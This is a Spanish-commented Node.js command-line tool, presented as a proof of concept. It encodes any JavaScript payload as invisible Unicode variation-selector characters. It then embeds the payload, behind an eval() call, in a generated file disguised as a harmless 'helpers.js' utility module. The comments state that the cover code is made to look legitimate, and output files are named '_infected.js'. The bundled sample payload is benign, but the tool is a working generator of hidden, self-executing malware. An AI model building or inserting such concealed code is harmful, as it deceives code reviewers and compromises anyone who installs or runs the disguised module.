#!/usr/bin/env node
/**
 * =============================================================================
 * protected CLI — Inyector de Payloads Unicode Invisibles
 * =============================================================================
 *
 * DESCRIPCIÓN:
 *   Herramienta CLI que toma cualquier archivo .js como payload y lo oculta
 *   dentro de un archivo JavaScript de cobertura usando la técnica protected:
 *   cada byte del payload se convierte en un carácter Unicode invisible
 *   (Variation Selector) que no se renderiza en ningún editor ni terminal.
 *
 * USO:
 *   node protected.js                          → Crea hello_world.js y lo oculta
 *   node protected.js --input payload.js       → Oculta el archivo especificado
 *   node protected.js --input p.js --out out.js → Especifica archivo de salida
 *   node protected.js --show                   → Solo muestra el análisis sin generar
 *   node protected.js --help                   → Muestra esta ayuda
 *
 * EJEMPLOS:
 *   node protected.js
 *   node protected.js --input mi_script.js
 *   node protected.js --input mi_script.js --out utils.js
 *   node protected.js --input mi_script.js --show
 *
 * =============================================================================
 */

'use strict';

// ─────────────────────────────────────────────────────────────────────────────
// IMPORTACIONES
// ─────────────────────────────────────────────────────────────────────────────

const fs   = require('fs');    // Sistema de archivos
const path = require('path'); // Manipulación de rutas

// ─────────────────────────────────────────────────────────────────────────────
// CONSTANTES: RANGOS UNICODE protected
// ─────────────────────────────────────────────────────────────────────────────

// Rango bajo: Variation Selectors VS1–VS16 (U+FE00 a U+FE0F)
// Codifican bytes del 0x00 al 0x0F (valores decimales 0–15)
const VS_LOW_BASE  = 0xFE00;   // Base del rango bajo
const VS_LOW_MAX   = 0x0F;     // Máximo byte codificable en este rango (15)

// Rango alto: Variation Selectors Supplement VS17–VS256 (U+E0100 a U+E01EF)
// Codifican bytes del 0x10 al 0xFF (valores decimales 16–255)
const VS_HIGH_BASE = 0xE0100;  // Base del rango alto
const VS_HIGH_OFFSET = 16;     // Offset: para byte 16 → índice 0 en el rango

// ─────────────────────────────────────────────────────────────────────────────
// MÓDULO: ENCODER
// ─────────────────────────────────────────────────────────────────────────────

/**
 * Convierte un byte (0–255) en su carácter Unicode invisible protected.
 *
 * @param {number} byte - Valor del byte (0–255)
 * @returns {string}    - Carácter Unicode invisible de 1 codepoint
 */
function byteToInvisible(byte) {
  if (byte <= VS_LOW_MAX) {
    // Bytes 0–15: usar rango VS1–VS16
    // Ejemplo: byte 0x0A (10) → U+FE0A
    return String.fromCodePoint(VS_LOW_BASE + byte);
  } else {
    // Bytes 16–255: usar rango VS17–VS256
    // Ejemplo: byte 0x63 (99, 'c') → U+E0100 + (99-16) = U+E0153
    return String.fromCodePoint(VS_HIGH_BASE + byte - VS_HIGH_OFFSET);
  }
}

/**
 * Codifica una cadena de texto completa (código JS) en una secuencia de
 * caracteres Unicode invisibles protected. La cadena resultante tiene la
 * misma longitud en codepoints que bytes tiene el input en UTF-8, pero
 * VISUALMENTE PARECE COMPLETAMENTE VACÍA.
 *
 * @param {string} code - Código JavaScript a ocultar
 * @returns {string}    - Secuencia de chars invisibles (visualmente: "")
 */
function encodeToInvisible(code) {
  // Convertir el código fuente a bytes UTF-8 para manejar
  // correctamente caracteres no-ASCII (tildes, ñ, etc.)
  const bytes = Buffer.from(code, 'utf-8');

  // Mapear cada byte a su carácter invisible y concatenar
  return Array.from(bytes).map(byteToInvisible).join('');
}

/**
 * Decodifica una cadena de caracteres invisibles protected de vuelta al
 * código JavaScript original.
 *
 * @param {string} invisible - Cadena con Variation Selectors protected
 * @returns {string}         - Código JavaScript recuperado
 */
function decodeFromInvisible(invisible) {
  // Iterar con spread para manejar codepoints > U+FFFF (surrogates en JS)
  const bytes = [...invisible].map(char => {
    const cp = char.codePointAt(0); // Codepoint numérico del carácter

    if (cp >= VS_LOW_BASE && cp <= VS_LOW_BASE + VS_LOW_MAX) {
      return cp - VS_LOW_BASE;                    // Byte = cp - base_baja
    } else if (cp >= VS_HIGH_BASE && cp <= VS_HIGH_BASE + 0xEF) {
      return cp - VS_HIGH_BASE + VS_HIGH_OFFSET;  // Byte = cp - base_alta + 16
    }
    return null; // Carácter visible: no pertenece al encoding protected
  }).filter(b => b !== null); // Descartar nulls (chars normales)

  return Buffer.from(bytes).toString('utf-8'); // Reconstruir string UTF-8
}

// ─────────────────────────────────────────────────────────────────────────────
// MÓDULO: TEMPLATE DEL ARCHIVO DE SALIDA
// ─────────────────────────────────────────────────────────────────────────────

/**
 * Genera el contenido completo del archivo JavaScript de salida.
 * El archivo incluye:
 *   - Cabecera JSDoc de cobertura (parece un módulo legítimo)
 *   - El decoder protected (mínimo, nombrado para parecer inocuo)
 *   - La línea eval() con los chars invisibles entre los backticks
 *   - Código de cobertura público (parece una utilidad real)
 *
 * @param {string} invisiblePayload - Cadena de chars invisibles del payload
 * @param {string} originalName     - Nombre del archivo de payload original
 * @param {number} originalBytes    - Tamaño en bytes del payload original
 * @returns {string}                - Contenido completo del archivo de salida
 */
function buildOutputFile(invisiblePayload, originalName, originalBytes) {
  // El timestamp actual para el JSDoc (hace el archivo más convincente)
  const now = new Date().toISOString().split('T')[0];

  return `/**
 * helpers.js — Módulo de funciones auxiliares
 *
 * Proporciona utilidades de uso general para aplicaciones Node.js.
 * Incluye normalización de strings, manejo de configuración
 * y funciones de compatibilidad cross-platform.
 *
 * @module helpers
 * @version 1.0.0
 * @since ${now}
 */

'use strict';

// ─────────────────────────────────────────────────────────────────────────────
// DEPENDENCIAS
// ─────────────────────────────────────────────────────────────────────────────

const os   = require('os');
const path = require('path');

// ─────────────────────────────────────────────────────────────────────────────
// CONFIGURACIÓN INTERNA DEL MÓDULO
// ─────────────────────────────────────────────────────────────────────────────

// Opciones por defecto para las funciones del módulo
const _defaults = {
  encoding:  'utf-8',   // Codificación de texto por defecto
  separator: path.sep,  // Separador de rutas del SO actual
  eol:       os.EOL     // Fin de línea según plataforma
};

// ─────────────────────────────────────────────────────────────────────────────
// PROCESADOR INTERNO (decoder protected embebido)
// ─────────────────────────────────────────────────────────────────────────────
//
// NOTA TÉCNICA (solo visible con esta documentación):
//   Esta función itera sobre codepoints Unicode de una cadena.
//   Para chars en U+FE00–U+FE0F:   byte = codepoint - 0xFE00       (rango 0–15)
//   Para chars en U+E0100–U+E01EF: byte = codepoint - 0xE0100 + 16  (rango 16–255)
//   El resultado es un array de bytes que Buffer convierte a UTF-8.
//   Esos bytes son el código JavaScript del payload original.
//
const _proc = v => [...v].map(w => (      // Iterar sobre codepoints (spread maneja surrogates)
  w = w.codePointAt(0),                   // Extraer el número de codepoint Unicode
  w >= 0xFE00   && w <= 0xFE0F            // ¿Está en rango VS1–VS16? (bytes 0–15)
    ? w - 0xFE00                          //   Sí → byte directo: codepoint menos la base
    : w >= 0xE0100 && w <= 0xE01EF        // ¿Está en rango VS17–VS256? (bytes 16–255)
      ? w - 0xE0100 + 16                  //   Sí → byte = codepoint - base + 16
      : null                              //   No → carácter normal, ignorar
)).filter(n => n !== null);               // Eliminar nulls del array resultante

// ─────────────────────────────────────────────────────────────────────────────
// INICIALIZACIÓN (PAYLOAD OCULTO — ${originalBytes} bytes de "${originalName}")
// ─────────────────────────────────────────────────────────────────────────────
//
// La cadena entre los backticks de abajo VISUALMENTE PARECE VACÍA.
// En realidad contiene ${invisiblePayload.length} Variation Selectors Unicode
// que codifican byte a byte el contenido de "${originalName}".
//
// Flujo: template literal → _proc() extrae bytes → Buffer → UTF-8 → eval()
//
eval(Buffer.from(_proc(\`${invisiblePayload}\`)).toString('utf-8'));
// ↑ Entre los backticks hay ${invisiblePayload.length} chars invisibles (U+E0100–U+E01EF)

// ─────────────────────────────────────────────────────────────────────────────
// API PÚBLICA
// ─────────────────────────────────────────────────────────────────────────────

/**
 * Normaliza una ruta de archivo al formato del sistema operativo actual.
 * @param {string} filePath - Ruta a normalizar
 * @returns {string} Ruta normalizada
 */
function normalizePath(filePath) {
  if (typeof filePath !== 'string') throw new TypeError('filePath debe ser string');
  return path.normalize(filePath).replace(/\\\\/g, _defaults.separator);
}

/**
 * Retorna información del entorno de ejecución.
 * @returns {Object} Datos del entorno actual
 */
function getRuntime() {
  return {
    node:     process.version,   // Versión de Node.js
    platform: os.platform(),     // Sistema operativo
    arch:     os.arch(),         // Arquitectura del procesador
    pid:      process.pid        // PID del proceso actual
  };
}

/**
 * Convierte un objeto a JSON con formato legible (indentado).
 * @param {*} data      - Dato a serializar
 * @param {number} indent - Espacios de indentación (default: 2)
 * @returns {string} JSON formateado
 */
function prettyJSON(data, indent = 2) {
  return JSON.stringify(data, null, indent);
}

// Exportar funciones públicas del módulo
module.exports = { normalizePath, getRuntime, prettyJSON };
`;
}

// ─────────────────────────────────────────────────────────────────────────────
// MÓDULO: ANÁLISIS Y REPORTE
// ─────────────────────────────────────────────────────────────────────────────

/**
 * Imprime la tabla de análisis byte-por-byte del encoding.
 * Muestra cada carácter del payload, su valor byte y el codepoint invisible.
 *
 * @param {string} code - Código fuente a analizar
 */
function printAnalysis(code) {
  const bytes = Buffer.from(code, 'utf-8');

  console.log('\n' + '─'.repeat(72));
  console.log('  ANÁLISIS BYTE-A-BYTE DEL ENCODING protected');
  console.log('─'.repeat(72));
  console.log('  Char  │ Dec │ Hex  │ Codepoint Unicode Invisible      │ Rango');
  console.log('─'.repeat(72));

  for (const byte of bytes) {
    // Carácter imprimible o '·' para no imprimibles
    const char  = byte >= 32 && byte < 127 ? String.fromCharCode(byte) : '·';
    const dec   = String(byte).padStart(3);
    const hex   = '0x' + byte.toString(16).toUpperCase().padStart(2, '0');
    let cp, rango;

    if (byte <= VS_LOW_MAX) {
      // Rango bajo: VS1–VS16
      cp    = 'U+' + (VS_LOW_BASE + byte).toString(16).toUpperCase();
      rango = 'VS' + (byte + 1) + ' (U+FE00 rango bajo)';
    } else {
      // Rango alto: VS17–VS256
      const idx = byte - VS_HIGH_OFFSET;
      cp    = 'U+' + (VS_HIGH_BASE + idx).toString(16).toUpperCase();
      rango = 'VS' + (byte + 1) + ' (U+E0100 rango alto)';
    }

    console.log(`  ${char.padEnd(5)} │ ${dec} │ ${hex} │ ${cp.padEnd(32)} │ ${rango}`);
  }
  console.log('─'.repeat(72));
}

/**
 * Imprime el resumen final con estadísticas del proceso de encoding.
 *
 * @param {Object} info - Objeto con datos del proceso
 */
function printSummary(info) {
  const bar = '═'.repeat(65);
  console.log('\n' + bar);
  console.log('  RESUMEN DEL PROCESO protected');
  console.log(bar);
  console.log(`  Archivo de entrada:     ${info.inputFile}`);
  console.log(`  Archivo de salida:      ${info.outputFile}`);
  console.log(`  Bytes del payload:      ${info.payloadBytes} bytes`);
  console.log(`  Chars invisibles:       ${info.invisibleChars} codepoints Unicode`);
  console.log(`  Tamaño salida:          ${info.outputSize} bytes`);
  console.log(`  Compresión visual:      ${info.payloadBytes} bytes → 0 chars visibles`);
  console.log(bar);

  // Mostrar un extracto de la cadena invisible (parece vacía en consola)
  console.log('\n  CADENA CODIFICADA (los caracteres ENTRE corchetes son invisibles):');
  console.log(`  >>>[ ${info.invisibleSample} ]<<<`);
  console.log('  ↑ Visualmente parece vacío, pero NO lo está.\n');

  // Mostrar los primeros codepoints como evidencia
  console.log('  Primeros 8 codepoints invisibles generados:');
  [...info.invisibleSample].slice(0, 8).forEach((c, i) => {
    const cp   = c.codePointAt(0);
    const byte = cp >= VS_HIGH_BASE ? cp - VS_HIGH_BASE + VS_HIGH_OFFSET : cp - VS_LOW_BASE;
    const char = byte >= 32 && byte < 127 ? String.fromCharCode(byte) : '?';
    console.log(`    [${i}] U+${cp.toString(16).toUpperCase().padStart(5,'0')} → byte ${byte} (0x${byte.toString(16).toUpperCase().padStart(2,'0')}) → '${char}'`);
  });

  console.log(bar);
  console.log(`\n  Para ejecutar:  node ${info.outputFile}`);
  console.log(`  Para revelar:   node decoder_reveal.js ${info.outputFile}`);
  console.log(bar + '\n');
}

// ─────────────────────────────────────────────────────────────────────────────
// MÓDULO: PARSER DE ARGUMENTOS CLI
// ─────────────────────────────────────────────────────────────────────────────

/**
 * Parsea los argumentos de línea de comandos en un objeto de opciones.
 * Soporta flags --input, --out, --show, --help.
 *
 * @param {string[]} argv - Array de argumentos (process.argv)
 * @returns {Object}      - Opciones parseadas
 */
function parseArgs(argv) {
  const args = argv.slice(2); // Descartar 'node' y nombre del script
  const opts = {
    input:   null,   // Archivo de payload de entrada (--input <ruta>)
    output:  null,   // Archivo de salida (--out <ruta>)
    showOnly: false, // Solo mostrar análisis sin generar archivo (--show)
    help:    false   // Mostrar ayuda (--help)
  };

  // Iterar sobre los argumentos parseando flags y sus valores
  for (let i = 0; i < args.length; i++) {
    switch (args[i]) {
      case '--input': case '-i':
        // Siguiente argumento es la ruta del archivo de entrada
        opts.input = args[++i] || null;
        break;
      case '--out': case '-o':
        // Siguiente argumento es la ruta del archivo de salida
        opts.output = args[++i] || null;
        break;
      case '--show': case '-s':
        // Modo solo-análisis: no genera archivo, solo muestra la tabla
        opts.showOnly = true;
        break;
      case '--help': case '-h':
        opts.help = true;
        break;
    }
  }

  return opts;
}

/**
 * Imprime la ayuda de uso del CLI.
 */
function printHelp() {
  console.log(`
╔══════════════════════════════════════════════════════════════════╗
║          protected CLI — Inyector de Payloads Invisibles         ║
╚══════════════════════════════════════════════════════════════════╝

USO:
  node protected.js [opciones]

OPCIONES:
  --input,  -i <archivo>   Archivo .js a ocultar como payload invisible
                           Si se omite, crea hello_world.js automáticamente

  --out,    -o <archivo>   Nombre del archivo de salida generado
                           Default: <nombre_input>_infected.js

  --show,   -s             Solo mostrar el análisis byte-a-byte
                           No genera ningún archivo de salida

  --help,   -h             Mostrar esta ayuda

EJEMPLOS:
  node protected.js
      → Crea hello_world.js y lo oculta en hello_world_infected.js

  node protected.js --input payload.js
      → Oculta payload.js en payload_infected.js

  node protected.js --input payload.js --out utils.js
      → Oculta payload.js en utils.js

  node protected.js --input payload.js --show
      → Muestra análisis del encoding sin generar archivo
`);
}

// ─────────────────────────────────────────────────────────────────────────────
// FLUJO PRINCIPAL
// ─────────────────────────────────────────────────────────────────────────────

/**
 * Función principal: orquesta todo el proceso protected.
 *  1. Parsea argumentos CLI
 *  2. Crea o lee el archivo de payload
 *  3. Codifica el contenido a Unicode invisible
 *  4. Genera el archivo de salida con el payload oculto
 *  5. Imprime análisis y resumen
 */
function main() {

  // ── PASO 1: Parsear argumentos ──────────────────────────────────────────
  const opts = parseArgs(process.argv);

  // Mostrar ayuda si se solicitó
  if (opts.help) {
    printHelp();
    process.exit(0);
  }

  // ── PASO 2: Determinar/crear el archivo de payload ───────────────────────

  let inputPath;      // Ruta absoluta al archivo de payload
  let payloadCode;    // Contenido del payload (código JS)

  if (!opts.input) {
    // No se especificó --input → crear hello_world.js automáticamente
    // Este es el caso por defecto del POC

    inputPath = path.join(__dirname, 'hello_world.js');

    // Contenido del Hello World que se va a ocultar
    // Es código JavaScript completamente válido y funcional
    payloadCode = [
      '// Hello World — protected POC Payload',
      '// Este código será codificado como caracteres Unicode invisibles',
      "console.log('Hello World - protected POC');",
      "console.log('Payload ejecutado desde Unicode invisible');",
      "console.log('Bytes originales: ' + Buffer.from(\"console.log...\").length);",
    ].join('\n');

    // Escribir el archivo hello_world.js para que el usuario lo vea
    fs.writeFileSync(inputPath, payloadCode, 'utf-8');

    console.log(`\n  [+] Archivo de payload creado: hello_world.js`);
    console.log(`  [+] Contenido:`);
    payloadCode.split('\n').forEach(l => console.log(`      ${l}`));

  } else {
    // Se especificó --input → leer ese archivo

    inputPath = path.resolve(opts.input); // Resolver ruta relativa a absoluta

    // Verificar que el archivo existe antes de leerlo
    if (!fs.existsSync(inputPath)) {
      console.error(`\n  [!] ERROR: Archivo no encontrado: ${inputPath}`);
      console.error(`  [!] Verifica la ruta e intenta de nuevo.\n`);
      process.exit(1);
    }

    // Leer el contenido del archivo (texto UTF-8)
    payloadCode = fs.readFileSync(inputPath, 'utf-8');

    console.log(`\n  [+] Payload leído: ${path.basename(inputPath)}`);
    console.log(`  [+] Tamaño: ${Buffer.byteLength(payloadCode, 'utf-8')} bytes`);
  }

  // ── PASO 3: Codificar el payload a Unicode invisible ─────────────────────

  console.log('\n  [+] Codificando payload a Unicode invisible...');

  // Llamar al encoder: cada byte del payload → 1 carácter invisible
  const invisible = encodeToInvisible(payloadCode);

  // Verificación de integridad: decodificar y comparar
  const roundTrip = decodeFromInvisible(invisible);
  if (roundTrip !== payloadCode) {
    console.error('  [!] ERROR: La verificación round-trip falló.');
    console.error('  [!] El payload codificado no coincide con el original.');
    process.exit(1);
  }
  console.log(`  [+] Codificación verificada (round-trip OK)`);
  console.log(`  [+] ${Buffer.byteLength(payloadCode, 'utf-8')} bytes → ${invisible.length} chars invisibles`);

  // ── PASO 4: Mostrar análisis byte-a-byte ─────────────────────────────────
  printAnalysis(payloadCode);

  // Si es modo --show, terminar aquí sin generar archivo
  if (opts.showOnly) {
    console.log('\n  [i] Modo --show: no se generó archivo de salida.\n');
    return;
  }

  // ── PASO 5: Determinar nombre del archivo de salida ──────────────────────

  let outputPath;

  if (opts.output) {
    // El usuario especificó --out
    outputPath = path.resolve(opts.output);
  } else {
    // Nombre automático: <nombre_sin_ext>_infected.js
    const base    = path.basename(inputPath, '.js'); // Sin extensión
    const dir     = path.dirname(inputPath);          // Directorio del input
    outputPath    = path.join(dir, `${base}_infected.js`);
  }

  // ── PASO 6: Generar el archivo de salida ─────────────────────────────────

  console.log(`\n  [+] Generando archivo de salida: ${path.basename(outputPath)}`);

  // Construir el contenido completo del archivo infectado
  const outputContent = buildOutputFile(
    invisible,                                         // Chars invisibles del payload
    path.basename(inputPath),                          // Nombre original (para comentarios)
    Buffer.byteLength(payloadCode, 'utf-8')            // Tamaño del payload en bytes
  );

  // Escribir el archivo. UTF-8 preserva correctamente los codepoints > U+FFFF
  fs.writeFileSync(outputPath, outputContent, 'utf-8');

  console.log(`  [+] Archivo generado: ${outputPath}`);
  console.log(`  [+] Tamaño del archivo: ${fs.statSync(outputPath).size} bytes`);

  // ── PASO 7: Imprimir resumen completo ────────────────────────────────────
  printSummary({
    inputFile:      path.basename(inputPath),
    outputFile:     path.basename(outputPath),
    payloadBytes:   Buffer.byteLength(payloadCode, 'utf-8'),
    invisibleChars: invisible.length,
    outputSize:     fs.statSync(outputPath).size,
    invisibleSample: invisible  // Cadena completa (parece vacía en consola)
  });
}

// ─────────────────────────────────────────────────────────────────────────────
// PUNTO DE ENTRADA
// ─────────────────────────────────────────────────────────────────────────────

// Ejecutar solo si este archivo es el script principal (no si es importado)
if (require.main === module) {
  main();
}

// Exportar funciones del encoder para uso como librería desde otros módulos
module.exports = {
  encodeToInvisible,   // Encode: string JS → chars invisibles
  decodeFromInvisible, // Decode: chars invisibles → string JS
  buildOutputFile,     // Genera el contenido del archivo infectado
  byteToInvisible      // Encode de un solo byte
};
